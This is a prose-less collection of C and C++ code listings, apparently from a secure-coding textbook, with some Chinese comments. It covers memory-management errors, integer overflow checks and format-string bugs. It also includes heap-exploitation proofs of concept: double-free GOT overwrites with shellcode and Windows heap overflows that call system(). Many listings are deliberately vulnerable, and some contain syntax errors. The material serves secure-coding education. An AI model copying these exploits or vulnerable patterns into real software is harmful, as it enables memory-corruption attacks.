...
delete sp; // error!

operator delete (sp); // correct!
```

```cpp
01 class B {
02 public:
03     void *operator new(size_t);
04     // no operator delete!
05     ...
06 };
07 ...
08 B *bp = new B; // uses member new
09 ...
10 delete bp; // uses global delete!
```

```cpp
1 void *addr = reinterpret_cast<void *>(0x000FE0000);
2 Register *rp = new (addr) Register;
3 ...
4 delete rp; // error!
5 ...
6 rp = new (addr) Register;
7 ...
8 rp->~Register(); // correct
```

```cpp
vector<Shape *> pic;
pic.push_back(new Circle);
pic.push_back(new Triangle);
pic.push_back(new Square);
// leaks memory when pic goes out of scope
```

```cpp
01 template <class Container>
02 inline void
03 releaseItems(Container &c) {
04   typename Container::iterator i;
05   for (i = c.begin(); i != c.end(); ++i) {
06     delete *i;
07   }
08 }
09 ...
10   vector<Shape *> pic;
11   ...
12   releaseItems(pic);
```

```cpp
01 vector<Shape *> pic;
02 pic.push_back(new Circle);
03 pic.push_back(new Triangle);
04 pic.push_back(new Square);
05 ...
06 list<Shape *> picture;
07 picture.push_back(pic[2]);
08 picture.push_back(new Triangle);
09 picture.push_back(pic[0]);
10 ...
11 releaseElems(picture);
12 releaseElems(pic); // oops!
```

```cpp
1 typedef std::shared_ptr<Shape> SP;
2 ...
3 vector<SP> pic;
4 pic.push_back(SP(new Circle));
5 pic.push_back(SP(new Triangle));
6 pic.push_back(SP(new Square));
7 // no cleanup necessary...
```

```cpp
01 vector<SP> pic;
02 pic.push_back(SP(new Circle));
03 pic.push_back(SP(new Triangle));
04 pic.push_back(SP(new Square));
05 ...
06 list<SP> picture;
07 picture.push_back(pic[2]);
08 picture.push_back(SP(new Triangle));
09 picture.push_back(pic[0]);
10 ...
11 // no cleanup necessary!
```

```cpp
01 class UserClass {
02 public:
03 // ...
04 UserClass(); // may throw
05 static void* operator new[](std::size_t);
06 static void operator delete[](void *ptr) {
07     if (some_condition)
08         throw std::runtime_error("deallocating a bad pointer");
09     // ...
10 }
11 };
12
13 void f(std::size_t nelems) {
14     UserClass *array = new UserClass[nelems];
15     // ...
16     delete[] array;
17 }
```

```cpp
1 #define unlink(P, BK, FD) { \
2     FD = P->fd; \
3     BK = P->bk; \
4     FD->bk = BK; \
5     BK->fd = FD; \
6 }
```

```cpp
01 #include <stdio.h>
02 #include <string.h>
03 int main(int argc, char *argv[]) {
04   char *first, *second, *third;
05   first = malloc(666);
06   second = malloc(12);
07   third = malloc(12);
08   strcpy(first, argv[1]);
09   free(first);
10  free(second);
11  free(third);
12  return(0);
13 }
```

```cpp
01 BK = bin;
02 FD = BK->fd;
03 if (FD != BK) {
04 while (FD != BK && S < chunksize(FD)) {
05 FD = FD->fd;
06 }
07 BK = FD->bk;
08 }
09 P->bk = BK;
10 P->fd = FD;
11 FD->bk = BK->fd = P;
```

```cpp
01 static char *GOT_LOCATION = (char *)0x0804c98c;
02 static char shellcode[] =
03 "\xeb\x0c\xjump12chars." /* jump */
04 "\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90";
05
06 int main(void) {
07 int size = sizeof(shellcode);
08 char *shellcode_location;
09 char *first, *second, *third, *fourth;
10 char *fifth, *sixth, *seventh;
11 shellcode_location = malloc(size);
12 strcpy(shellcode_location, shellcode);
13 first = malloc(256);
14 second = malloc(256);
15 third = malloc(256);
16 fourth = malloc(256);
17 free(first);
18 free(third);
19 fifth = malloc(128);
20 free(first); // double-free
21 sixth = malloc(256);
22 *((char **)(sixth+0)) = GOT_LOCATION-12;
23 *((char **)(sixth+4)) = shellcode_location;
24 seventh = malloc(256);
25 strcpy(fifth, "something");
26 return 0;
27 }
```

```cpp
01 static char *GOT_LOCATION = (char *)0x0804c98c;
02 static char shellcode[] =
03 "\xeb\x0c\xjump12chars_" /* jump */
04 "\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90";
05 int main(void){
06 int size = sizeof(shellcode);
07 char *shellcode_location;
08 char *first,*second,*third,*fourth,*fifth,*sixth;
09 shellcode_location = malloc(size);
10 strcpy(shellcode_location, shellcode);
11 first = malloc(256);
12 second = malloc(256);
13 third = malloc(256);
14 fourth = malloc(256);
15 free(first);
16 free(third);
17 fifth = malloc(128); // sets up initial conditions
18 *((char **)(first+0)) = GOT_LOCATION - 12;
19 *((char **)(first+4)) = shellcode_location;
20 sixth = malloc(256);
21 strcpy(fifth, "something");
22 return 0;
23 }
```

```c
01 unsigned char shellcode[] = "\x90\x90\x90\x90\x90";
02 unsigned char malArg[] = "0123456789012345"
03 "\x05\x00\x00\x03\x00\x00\x00\x00\x08\x00\x00"
04 "\x88\xf5\x12\x00\x00\x40\x90\x40\x90\x40\x00";
05
06 void mem() {
07 HANDLE hp;
08 HLOCAL h1 = 0, h2 = 0, h3 = 0, h4 = 0;
09 hp = HeapCreate(0, 0x10000, 0x100000);
10 h1 = HeapAlloc(hp, HEAP_ZERO_MEMORY, 16);
11 h2 = HeapAlloc(hp, HEAP_ZERO_MEMORY, 128);
12 h3 = HeapAlloc(hp, HEAP_ZERO_MEMORY, 16);
13 HeapFree(hp,0,h2);
14 memcpy(h1, malArg, 32);
15 h4 = HeapAlloc(hp, HEAP_ZERO_MEMORY, 128);
16 return;
17 }
18
19 int main(void) {
20 mem();
21 return 0;
22 }
```

```c
int mem(char *buf) {
    HLOCAL h1 = 0, h2 = 0;
    HANDLE hp;

    hp = HeapCreate(0, 0x1000, 0x10000);
    if (!hp) return -1;
    h1 = HeapAlloc(hp, HEAP_ZERO_MEMORY, 260);
    strcpy((char *)h1, buf);
    h2 = HeapAlloc(hp, HEAP_ZERO_MEMORY, 260);
    puts("we never get here");
    return 0;
}

int main(void) {
    HMODULE l;
    l = LoadLibrary("wmvcore.dll");
    buildMalArg();
    mem(buffer);
    return 0;
}
```

```c
01 char buffer[1000] = "";
02 void buildMallocArg() {
03 int addr = 0, i = 0;
04 unsigned int systemAddr = 0;
05 char tmp[8] = "";
06 systemAddr = GetAddress("msvcrt.dll", "system");
07 for (i=0; i < 66; i++) strcat(buffer, "DDDD");
08 strcat(buffer, "\xeb\x14");
09 strcat(buffer, "\x44\x44\x44\x44\x44\x44\x44\x44");
10 strcat(buffer, "\x73\x68\x68\x58\x70\x88");
11 strcat(buffer, "\x4c\x40\x5d\x5d\x7c\x7c");
12 for (i = 0; i < 21; i++) strcat(buffer, "\x90");
13 strcat(buffer,
14 "\x33\xc0\x50\x50\x68\x63\x61\x6c\x63\x54\x5b\x50\x50\x53\x89");
15 fixaddresses(tmp, systemAddr);
16 strcat(buffer, tmp);
17 strcat(buffer, "\xFF\xD1\x90\x90\x90");
18 return;
19 }
```





```
1 [ SetUnhandledExceptionFilter(myTopLevelFilter); ]
2 mov ecx, dword ptr [esp+4]
3 mov eax, dword ptr ds:[7C5D044Ch]
4 mov dword ptr ds:[7C5D044Ch], ecx
5 ret 4
```

```
01 typedef struct _unalloc {
02     PVOID fp;
03     PVOID bp;
04 } unalloc, *Punalloc;
05     char shellcode[] = "\x90\x90\x90\x90\xb0\x06\x90\x90\x90";
06     int main(int argc, char * argv[]) {
07     Punalloc h1;
08     HLOCAL h2 = 0;
09     HANDLE hp;
10     hp = HeapCreate(0, 0x1000, 0x10000);
11     h1 = (Punalloc)HeapAlloc(hp, HEAP_ZERO_MEMORY, 32);
12     HeapFree(hp, 0, h1);
13     h1->fp = (PVOID)(0x042B17C - 4);
14     h1->bp = shellcode;
15     h2 = HeapAlloc(hp, HEAP_ZERO_MEMORY, 32);
16     HeapFree(hp, 0, h2);
17     return 0;
18 }
```

```
01 char buffer[10000] = "";
02 int main(int argc, char *argv[]) {
03 HANDLE hp;
04 HLOCAL h1, h2, h3, h4, h5, h6, h7, h8, h9;
05
06 hp = HeapCreate(0,0x10000,0x10000);
07 h1 = HeapAlloc(hp, HEAP_ZERO_MEMORY, 16);
08 memset(h1, 'a', 16);
09 h2 = HeapAlloc(hp, HEAP_ZERO_MEMORY, 16);
10 memset(h2, 'b', 16);
11 h3 = HeapAlloc(hp, HEAP_ZERO_MEMORY, 32);
12 memset(h3, 'c', 32);
13 h4 = HeapAlloc(hp, HEAP_ZERO_MEMORY, 16);
14 memset(h4, 'd', 16);
15 h5 = HeapAlloc(hp, HEAP_ZERO_MEMORY, 8);
16 memset(h5, 'e', 8);
17 HeapFree(hp, 0, h2);
18 HeapFree(hp, 0, h3);
19 HeapFree(hp, 0, h3);
20 h6 = HeapAlloc(hp, 0, 64);
21 memset(h6, 'f', 64);
22 strcpy((char *)h4, buffer);
23 h7 = HeapAlloc(hp, 0, 16);
24 puts("Never gets here.");
25 }
```

```
freeing h2: 00BA06A0
List head for FreeList[0] 00BA0178-->00BA0708
Forward Links:
Chunk in FreeList[0] -> chunk: 00BA0178
Backward Links:
Chunk in FreeList[0] -> chunk: 00BA0178
List head for FreeList[3] 00BA0190-->00BA06A0
Forward Links:
Chunk in FreeList[3] -> chunk: 00BA0190
Backward Links:
Chunk in FreeList[3] -> chunk: 00BA0190

00BA0000+
0680 03 00 08 00 00 00 01 08 00 61 61 61 61 61 61 61 61 ..... .aaaaaaaa
0690 61 61 61 61 61 61 61 61 03 00 03 00 00 00 08 00 aaaaaaa .........
06a0 90 01 ba 00 90 01 ba 00 62 62 62 62 62 62 62 62 62 .........bbbbbbbb
06b0 05 00 03 ba 00 00 01 08 00 63 63 63 63 63 63 63 63 .........cccccccc
06c0 63 63 63 63 63 63 63 63 63 63 63 63 63 63 63 cccccccccccccccc
06d0 63 63 63 63 63 63 63 63 03 00 05 00 00 01 08 00 ccccccccc.......
06e0 64 64 64 64 64 64 64 64 64 64 64 64 64 64 64 dddddddddddddddd
06f0 02 00 03 00 00 01 08 00 65 65 65 65 65 65 65 65 .........eeeeeee
0700 20 01 02 00 00 10 00 00 78 01 ba 00 78 01 ba 00 .....x..x...
```

```
freeing h3 (1st time): 00BA06B8
List head for FreeList[0] 00BA0178-->00BA0708
Forward links:
Chunk in FreeList[0] -> chunk: 00BA0178
Backward links:
Chunk in FreeList[0] -> chunk: 00BA0178
List head for FreeList[8] 00BA01B8->00BA06A0
Forward links:
Chunk in FreeList[8] -> chunk: 00BA01B8
Backward links:
Chunk in FreeList[8] -> chunk: 00BA01B8

00BA0000+:
0680 03 00 08 00 00 01 08 00 61 61 61 61 61 61 61 61 ........aaaaaaaa
0690 61 61 61 61 61 61 61 61 61 08 00 03 00 00 00 08 00 aaaaaaaa........
06a0 b8 01 ba 00 b8 01 ba 00 62 62 62 62 62 62 62 62 ..........bbbbbbbb
06b0 05 00 03 00 00 01 08 00 63 63 63 63 63 63 63 63 ........cccccccc
06c0 63 63 63 63 63 63 63 63 63 63 63 63 63 63 cccccccccccccccc
06d0 63 63 63 63 63 63 63 03 00 08 00 00 01 08 00 cccccccc........
06e0 64 64 64 64 64 64 64 64 64 64 64 64 64 64 dddddddddddddddd
06f0 02 00 03 00 00 01 08 00 65 65 65 65 65 65 65 65 ........eeeeeeee
0700 20 01 02 00 00 10 00 00 78 01 ba 00 78 01 ba 00 .......X..X..X..
```

```
freeing h3 (2nd time): 00BA06B8
List head for FreeList[0] 00BA0178-->00BA06A0
Forward links:
Chunk in FreeList[0] -> chunk: 00BA0178
Backward links:
Chunk in FreeList[0] -> chunk: 00BA0178

00BA0000+
0680 03 00 08 00 00 01 08 00 61 61 61 61 61 61 61 61 ........aaaaaaaa
0690 61 61 61 61 61 61 61 61 61 2d 01 03 00 00 10 08 00 00 aaaaaaaa-.........
06a0 78 01 ba 00 78 01 ba 00 62 62 62 62 62 62 62 62 x...x...bbbbbbbb
06b0 05 00 03 00 00 01 08 00 63 63 63 63 63 63 63 63 ........cccccccc
06c0 63 63 63 63 63 63 63 63 63 63 63 63 63 63 63 cccccccccccccccc
06d0 63 63 63 63 63 63 63 00 00 00 00 01 08 00 ccccccc.......
06e0 64 64 64 64 64 64 64 64 64 64 64 64 64 64 64 dddddddddddddddd
06f0 02 00 03 00 00 01 08 00 65 65 65 65 65 65 65 65 ........eeeeeeee
0700 20 01 0d 00 00 10 00 00 78 01 ba 00 78 01 ba 00 .......x...X...
```

```
1 /* caesar.c */
2 #define LINELENGTH 80
3 /* ... */
4 if (!(inbuf = malloc(LINELENGTH)))
5 errx(1, "Couldn't allocate memory.");
6 while (fgets(inbuf, 100, infile)
```

```
[...]lots of invalid read/write messages...[]
==22501== Invalid write of size 1
==22501== at 0x401EB42: memcpy(mc_replace_strmem.c:406)
==22501== by 0x4085102: _IO_getline_info(in /lib/tls/...
==22501== by 0x4084FEE: _IO_getline(in /lib/tls/...
==22501== by 0x4083F18: fgets(in /lib/tls/i686/cmov/libc-2.3.6.so)
==22501== by 0x804888D: main (caesar.c:46)
==22501== Address 0x4160307 is 15 bytes after block of size 80 alloc'd
==22501== at 0x401C621: malloc (vg_replace_malloc.c:149)
==22501== by 0x80487CA: main (caesar.c:43)
[...]
==22501== ERROR SUMMARY: 52 errors from 7 contexts
==22501== malloc/free: in use at exit: 2,032 bytes in 27 blocks.
==22501== malloc/free: 27 allocs, 0 frees, 2,032 bytes allocated.
```

```
1 /* in decrypt() of caesar.c */
2 int i;
3 /* ... */
4 if ((rot < 0) || ( rot >= 26))
5   errx(i, "bad rotation value");
```

```
==20338== SyscallParam memexit_group contains uninitialized byte(s)
==20338== at 0x40BC4F4: _Exit (in /lib/tls/i686/cmov/libc-2.3.6.so)
==20338== by 0x40F8092: errx(in /lib/tls/i686/cmov/libc-2.3.6.so)
==20338== by 0x80488CC: decrypt (caesar.c:62)
==20338== by 0x8048848: main (caesar.c:51)
==20338==
==20338== ERROR SUMMARY: 1 errors from 1 contexts
```

```
==6436== 1,300 bytes in 13 blocks are lost in loss record 4 of 4
==6436== at 0x4022AB8: malloc (vg_replace_malloc.c:207)
==6436== by 0x80488FB: decrypt (caesar.c:64)
==6436== by 0x8048863: main (caesar.c:51)
==6436==
==6436==
==6436== LEAK SUMMARY:
==6436== definitely lost: 1,432 bytes in 27 blocks.
==6436== possibly lost: 0 bytes in 0 blocks.
==6436== still reachable: 704 bytes in 2 blocks.
==6436== suppressed: 0 bytes in 0 blocks.
```

```
unsigned int ui;
ui = UINT_MAX; // e.g., 4,294,967,295 on x86-32
ui++;
printf("ui = %u\n", ui); // ui = 0
ui = 0;
ui--;
printf("ui = %u\n", ui); // ui = 4,294,967,295 on x86-32
```

```
1 unsigned int i, j, sum;
2 if (sum + i > UINT_MAX) // cannot happen, because sum + i wraps
3 too_big();
4 else
5 sum += i;
```

```
1 if (i > UINT_MAX - sum) // much better!
2     too_big();
3 else
4     sum += i;
```

```
1 if (sum - j < 0) // cannot happen, because sum - j wraps
2 negative();
3 else
4 sum -= j;
```

```
int i;
i = INT_MAX; // 2,147,483,647
i++;
printf("i = %d\n", i); /* i = -2,147,483,648 */
```

```
1 i = INT_MIN; // -2,147,483,648;
2 i--;
3 printf("i = %d\n", i); /* i = 2,147,483,647 */
```

```
// undefined or wrong for the most negative value
#define abs(n) ((n) < 0 ? -(n) : (n))
```

```
01 int my_atoi(const unsigned char *s) {
02     _Bool neg;
03     int val = 0;
04     if (neg = *s == '-')
05         ++s;
06     while (isdigit(*s)) {
07         if (val > INT_MAX/10)     // this check is correct
08             err: report_error("atoi overflow"); // assumed to not return
09         else
10             val *= 10;
11         int i = *s++ - '0';   // C Standard requires *s - '0' to work
12         if (i > INT_MAX - val)  // this check is correct
13             goto err;
14         val += i;
15     }
16     return neg ? -val : val;
17 }
```

```
mytypedef_t x;
printf("%lu", (unsigned long long) x);
```

```
01 mytypedef_t x;
02 uintmax_t temp;
03 /* ... */
04 temp = x; /* always secure*/
05
06 /* ... change the value of temp ... */
07
08 if (temp <= MYTYPEDEF_MAX) {
09     x = temp;
10 }
```

```
1 signed char cresult, c1, c2, c3;
2 c1 = 100;
3 c2 = 3;
4 c3 = 4;
5 cresult = c1 * c2 / c3;
```





unsigned char uc = UCHAR_MAX; // 0xFF
int i = ~uc;

unsigned long int ul = ULONG_MAX;
signed char sc;
sc = (signed char)ul; /* 强制转换消除警告 */

unsigned long int ul = ULONG_MAX;
signed char sc;
if (ul <= SCHAR_MAX) {
    sc = (signed char)ul; /* 使用强制转换消除警告 */
}
else {
    /* 处理错误条件 */
}

signed long int sl = LONG_MAX;
signed char sc = (signed char)sl; /* 强制转换消除警告 */

signed long int sl = LONG_MAX;
signed char sc;
if ( (sl < SCHAR_MIN) || (sl > SCHAR_MAX) ) {
    /* 处理错误条件 */
}
else {
    sc = (signed char)sl; /* 使用强制转换消除警告 */
}

unsigned int ui = ULONG_MAX;
signed char c = -1;
if (c == ui) {
puts("Why is -1 = 4,294,967,295???");
}

signed int si = INT_MIN;
unsigned int ui = (unsigned int)si; /* 强制转换消除警告 */

signed int si = INT_MIN;
unsigned int ui;
if (si < 0) {
/* 处理错误条件 */
}
else {
ui = (unsigned int)si; /* 强制转换消除警告 */
}

int si = -3;
unsigned int ui = si;
printf("ui = %u\n", ui); /* ui = 65533 */
si = ui;
printf("si = %d\n", si); /* si = -3 */

si1 + si2
mov eax, dword ptr [si1]
add eax, dword ptr [si2]

ui1 + ui2
mov eax, dword ptr [ui1]
add eax, dword ptr [ui2]

si1 = si1 + si2;
    mov eax, dword ptr [si1]
    add eax, dword ptr [si2]
    mov ecx, dword ptr [ebp-8]
    adc ecx, dword ptr [ebp-18h]
ui1 = ui1 + ui2;
    mov eax, dword ptr [ui1]
    add eax, dword ptr [ui2]
    mov ecx, dword ptr [ebp-28h]
    adc ecx, dword ptr [ebp-38h]

_Bool add(int lhs, int rhs, int *sum) {
  __asm {
    mov eax, dword ptr [lhs]
    add eax, dword ptr [rhs]
    mov ecx, dword ptr [sum]
    mov dword ptr [ecx], eax
    jo short j1
    mov al, 1 // 1 表示成功
    jmp short j2
  j1:
    xor al, al // 0 表示失败
  j2:
  };
}

int a = /* ... */;
int b = /* ... */;

if ( add_int(a, b, &sum) && add_int(sum, 3, &sum) ) {
/* 正常 */
}
else {
/* 溢出 */
}

signed int si1, si2, sum;

/* 初始化 si1 和 si2 */

unsigned int usum = (unsigned int)si1 + si2;

if ((usum ^ si1) & (usum ^ si2) & INT_MIN) {
/* 处理错误条件 */
} else {
sum = si1 + si2;
}

signed int si1, si2, sum;

/* 初始化 si1 和 si2 */

if ((si2 > 0 && si1 > INT_MAX - si2) ||
    (si2 < 0 && si1 < INT_MIN - si2)) {
    /* 处理错误条件 */
}
else {
    sum = si1 + si2;
}

_Bool add_size_t(size_t lhs, size_t rhs, size_t *sum) {
  __asm {
    mov eax, dword ptr [lhs]
    add eax, dword ptr [rhs]
    mov ecx, dword ptr [sum]
    mov dword ptr [ecx], eax
    jc short j1
    mov al, 1 // 1 表示成功
    jmp short j2
  j1:
    xor al, al // 0 表示失败
  j2:
  };
}

unsigned int ui1, ui2, usum;

/* 初始化 ui1 和 ui2 */

if (UINT_MAX - ui1 < ui2) {
/* 处理错误条件 */
}
else {
usum = ui1 + ui2;
}

unsigned int ui1, ui2, usum;

/* 初始化 ui1 和 ui2 */

usum = ui1 + ui2;
if (usum < ui1) {
/* 处理错误条件 */
}

si1 - si2

mov eax, dword ptr [si1]
sub eax, dword ptr [si2]
mov ecx, dword ptr [ebp-0E0h]
sbb ecx, dword ptr [ebp-0F0h]

signed int si1, si2, result;

/* 初始化 si1 和 si2 */

if ((si1 ^ si2) & (((unsigned int)si1 - si2) ^ si1) & INT_MIN) {
/* 处理错误条件 */
}
else {
result = si1 - si2;
}

unsigned int ui1, ui2, udiff;

/* 初始化 ui1 和 ui2 */

if (ui1 < ui2){
    /* 处理错误条件 */
}
else {
    udiff = ui1 - ui2;
}

unsigned int ui1, ui2, udiff ;

/* 初始化 ui1 和 ui2 */

udiff = ui1 - ui2;
if (udiff > ui1) {
/* 处理错误条件 */
}

if (OperandSize == 8) {
AX = AL * SRC;
else {
if (OperandSize == 16) {
DX:AX = AX * SRC;
}
else // OperandSize == 32
EDX:EAX = EAX * SRC;
}
}

int si1 = /* 某个值 */;
int si2 = /* 某个值 */;
int si_product = si1 * si2;
mov eax, dword ptr [si1]
imul eax, dword ptr [si2]
mov dword ptr [si_product], eax

unsigned int ui1 = /* 某个值 */;
unsigned int ui2 = /* 某个值 */;
unsigned int ui_product = ui1 * ui2;
mov eax, dword ptr [ui1]
imul eax, dword ptr [ui2]
mov dword ptr [ui_product], eax

unsigned int ui1 = /* 某个值 */;
unsigned int ui2 = /* 某个值 */;
unsigned int product;

/* 初始化 ui1 和 ui2 */

static_assert(
    sizeof(unsigned long long) >= 2 * sizeof(unsigned int),
    "Unable to detect wrapping after multiplication"
);

unsigned long long tmp = (unsigned long long)ui1 *
    (unsigned long long)ui2;
if (tmp > UINT_MAX) {
/* 处理无符号绕环 */
}
else {
product = (unsigned int)tmp;
}

/* 初始化 si1 和 si2 */

static_assert(
sizeof(long long) >= 2 * sizeof(int),
"Unable to detect overflow after multiplication"
);

long long tmp = (long long)si1 * (long long)si2;

if ( (tmp > INT_MAX) || (tmp < INT_MIN) ) {
/* 处理有符号溢出 */
}
else {
result = (int)tmp;
}

unsigned int ui1 = /* 某个值 */;
unsigned int ui2 = /* 某个值 */;
unsigned int product;

if (ui1 > UINT_MAX/ui2) {
/* 处理无符号绕环 */
}
else {
product = ui1 * ui2;
}

signed int si1 = /* 某个值 */;
signed int si2 = /* 某个值 */;
signed int product;

if (si1 > 0) { /* si1 为正数 */
if (si2 > 0) { /* si1 和 si2 都为正数 */
if (si1 > (INT_MAX / si2)) {
/* 处理错误条件 */
}
} /* 结束 if：si1 和 si2 都为正数 */
else { /* si1 为正，si2 为非正 */
if (si2 < (INT_MIN / si1)) {
/* 处理错误条件 */
}
} /* si1 为正，si2 为非正 */
} /* 结束 if：si1 为正 */
else { /* si1 为非正 */
if (si2 > 0) { /* si1 为非正，si2 为正 */
if (si1 < (INT_MIN / si2)) {
/* 处理错误条件 */
}
} /* 结束 if：si1 为非正，si2 为正 */
else { /* si1 和 si2 都为非正 */
if ((si1 != 0) && (si2 < (INT_MAX / si1))) {
/* 处理错误条件 */
}
} /* 结束 if：si1 和 si2 都为非正 */
} /* 结束 if：si1 为非正 */

product = si1 * si2;

int si_dividend = /* 某个值 */;
int si_divisor = /* 某个值 */;
int si_quotient = si_dividend / si_divisor;
mov eax, dword ptr [si_dividend]
cdq
idiv dword ptr [si_divisor]
mov dword ptr [si_quotient], eax

unsigned int ui_dividend = /* 某个值 */;
unsigned int ui_divisor = /* 某个值 */;
unsigned int ui_quotient = ui_dividend / ui_divisor;
mov eax, dword ptr [ui_dividend]
xor edx, edx
div dword ptr [ui_divisor]
mov dword ptr [ui_quotient], eax

signed long sl1 = /* 某个值 */;
signed long sl2 = /* 某个值 */;
signed long quotient;

/* 初始化 sl1 和 sl2 */

if ( (sl2 == 0) || ( (sl1 == LONG_MIN) && (sl2 == -1) ) ) {
/* 处理错误条件 */
}
else {
quotient = sl1 / sl2;
}

signed long sl1, sl2, result;
/* 初始化 sl1 和 sl2 */
result = sl1 % sl2;

signed long sl1, sl2, result;

/* 初始化 sl1 和 sl2 */

if ( (sl2 == 0 ) || ( (sl1 == LONG_MIN) && (sl2 == -1) ) ) {
/* 处理错误条件 */
}
else {
result = sl1 % sl2;
}




#include <windows.h>
#include <climits.h>

int main(int argc, char* argv[]) {
  int x, y;

  __try {
    x = 5;
    y = 0;
    x = x / y;
  }
  __except (GetExceptionCode() ==
    EXCEPTION_INT_DIVIDE_BY_ZERO ?
    EXCEPTION_EXECUTE_HANDLER :
    EXCEPTION_CONTINUE_SEARCH) {
    puts("Divide by zero error.");
  }

  __try {
    x = INT_MIN;
    y = -1;
    x = x / y;
  }
  __except (GetExceptionCode() ==
    EXCEPTION_INT_OVERFLOW ?
    EXCEPTION_EXECUTE_HANDLER : EXCEPTION_CONTINUE_SEARCH) {
    puts("Integer overflow during division.");
  }

  __try {
    x = INT_MAX;
    x++;
    printf("x = %d.\n", x);
  }
  __except (GetExceptionCode() ==
    EXCEPTION_INT_OVERFLOW ?
    EXCEPTION_EXECUTE_HANDLER :
    EXCEPTION_CONTINUE_SEARCH) {
    puts("Integer overflow during increment.");
  }

  /* ... */
}

01 unsigned int ui1;
02 unsigned int ui2;
03 unsigned int uresult;
04 /* Initialize ui1 and ui2 */
05 if (ui2 >= sizeof(unsigned int)*CHAR_BIT) {
06 /* handle error condition */
07 }
08 else {
09 uresult = ui1 << ui2;
10 }

01 unsigned int ui1;
02 unsigned int ui2;
03 unsigned int uresult;
04
05 /* Initialize ui1 and ui2 */
06
07 if (ui2 >= sizeof(unsigned int)*CHAR_BIT) {
08 /* handle error condition */
09 } else {
10 uresult = ui1 << ui2;
11 }

```c
int rc = 0;
char stringify = 0x80000000;
char buf[sizeof("256")];
rc = snprintf(buf, "%u", stringify >> 24);
if (rc == -1 || rc >= sizeof(buf)) {
/* handle error */
}
```

01 void getComment(size_t len, char *src) {
02     size_t size;
03     size = len - 2;
04     char *comment = (char *)malloc(size + 1);
05     memcpy(comment, src, size);
06     return;
07 }
08
09 int main(int argc, char *argv[]) {
10     getComment(1, "Comment ");
11     return 0;
12 }

```c
void initialize_array(int size) {
  if (size < MAX_ARRAY_SIZE) {
    array = malloc(size);
    /* initialize array */
  } else {
    /* handle error */
  }
}
```

1 int main(int argc, char *argv[]) {
2     unsigned short int total;
3     total = strlen(argv[1]) + strlen(argv[2]) + 1;
4     char *buff = (char *)malloc(total);
5     strcpy(buff, argv[1]);
6     strcat(buff, argv[2]);
7     /* ... */
8 }

char *char_arr_dup(char *s, long size) {
    unsigned short bufSize = size;
    char *buf = (char *)malloc(bufSize);
    if (buf) {
        memcpy(buf, s, size);
        return buf;
    }
    return NULL;

01 int *table = NULL;
02 int insert_in_table(int pos, int value) {
03     if (!table) {
04         table = (int *)malloc(sizeof(int) * 100);
05     }
06     if (pos > 99) {
07         return -1;
08     }
09     table[pos] = value;
10     return 0;
11 }

char a[MAX_ARRAY_SIZE] = /* initialize */;
size_t cnt = /* initialize */;

for (unsigned int i = cnt-2; i >= 0; i--) {
a[i] += a[i+1];
}

```cpp
1 for (int i = cnt-2; i >= 0; i--) {
2     a[i] += a[i+1];
3 }
```

1 for (size_t i = cnt-2; i != SIZE_MAX; i--) {
2 a[i] += a[i+1];
3 }

```c
void* CreateStructs(size_t StructSize, size_t HowMany) {
    return malloc(StructSize * HowMany);
}
```

1 /* ... . */
2 char a[RSIZE_MAX];
3 for (rsize_t i = 0; i < RSIZE_MAX; i++) {
4 a[i] = '\0';
5 }
6 /* ... . */

```c
int x = /* nondeterministic value */;
x = x + 100 - 1000;
```

1 int x = /* nondeterministic value */;
2 int y = /* nondeterministic value */;
3 x = x + 100 - y;

1 unsigned int ui1, ui2, usum;
2 /* Initialize ui1 and ui2 */
3 if (UINT_MAX - ui1 < ui2) {
4 /* handle error condition */
5 }
6 else {
7 usum = ui1 + ui2;
8 }

01 signed int si1, si2, result;
02 /* Initialize si1 and si2 */
03 if (si1 > 0) {
04 if (si2 > 0) {
05 if (si1 > (INT_MAX / si2)) {
06 /* handle error condition */
07 }
08 }
09 else {
10 if (si2 < (INT_MIN / si1)) {
11 /* handle error condition */
12 }
13 }
14 }
15 else {
16 if (si2 > 0) {
17 if (si1 < (INT_MIN / si2)) {
18 /* handle error condition */
19 }
20 }
21 else {
22 if ((si1!=0) && (si2<(INT_MAX/si1))) {
23 /* handle error condition */
24 }
25 }
26 }
27 result = si1 * si2;

```c
1 unsigned int ui1, ui2, usum;
2
3 /* Initialize ui1 and ui2 */
4
5 usum = ui1 + ui2;
6 if (usum < ui1) {
7 /* handle error condition */
8 }
```

01 bool UAdd(size_t a, size_t b, size_t *r) {
02   __asm {
03     mov eax, dword ptr [a]
04     add eax, dword ptr [b]
05     mov ecx, dword ptr [r]
06     mov dword ptr [ecx], eax
07     jc short j1
08     mov al, 1 // 1 is success
09     jmp short j2
10 j1:
11     xor al, al // 0 is failure
12 j2:
13   };
14 }

01 int main(int argc, char *const *argv) {
02     unsigned int total;
03     if (UAdd(strlen(argv[1]), 1, &total) &&
04         UAdd(total, strlen(argv[2]), &total)) {
05         char *buff = (char *)malloc(total);
06         strcpy(buff, argv[1]);
07         strcat(buff, argv[2]);
08     else {
09         abort();
10     }
11 }

1 Wtype __addvsi3(Wtype a, Wtype b) {
2   const Wtype w = a + b;
3   if (b >= 0 ? w < a : w > a)
4     abort ();
5   return w;
6 }
7 }

01 // C4244_level4.cpp
02 // compile with: /W4
03 int aa;
04 unsigned short bb;
05 int main(void) {
06     int b = 0, c = 0;
07     short a = b + c; // C4244
08     bb += c; // C4244
09     bb = bb + c; // C4244
10 }

#include <stdio.h>
#include <string.h>

void usage(char *pname) {
    char usageStr[1024];
    snprintf(usageStr, 1024,
             "Usage: %s <target>\n", pname);
    fprintf(usageStr);
}

int main(int argc, char * argv[]) {
    if (argc > 0 && argc < 2) {
        usage(argv[0]);
        exit(-1);
    }
}

01 int average(int first, ...) {
02   int count = 0, sum = 0, i = first;
03   va_list marker;
04
05   va_start(marker, first);
06   while (i != -1) {
07     sum += i;
08     count++;
09     i = va_arg(marker, int);
10   }
11   va_end(marker);
12   return(sum ? (sum / count) : 0);
13 }

1 #define _ADDRESSOF(v) (&(v))
2 #define _INTSIZEOF(n) \
3 ((sizeof(n)+sizeof(int)-1) & ~(sizeof(int)-1))
4 typedef char *va_list;
5 #define va_start(ap,v) (ap=(va_list)_ADDRESSOF(v)+_INTSIZEOF(v))
6 #define va_arg(ap,t) (*(t *)((ap+=_INTSIZEOF(t))-_INTSIZEOF(t)))
7 #define va_end(ap) (ap = (va_list)0)

1 char buffer[512];
2 sprintf(buffer, "Wrong command: %s\n", user);

1 char outbuf[512];
2 char buffer[512];
3 sprintf(
4     buffer,
5     "ERR Wrong command: %.400s",
6     user
7 );
8 sprintf(outbuf, buffer);

1 int i;
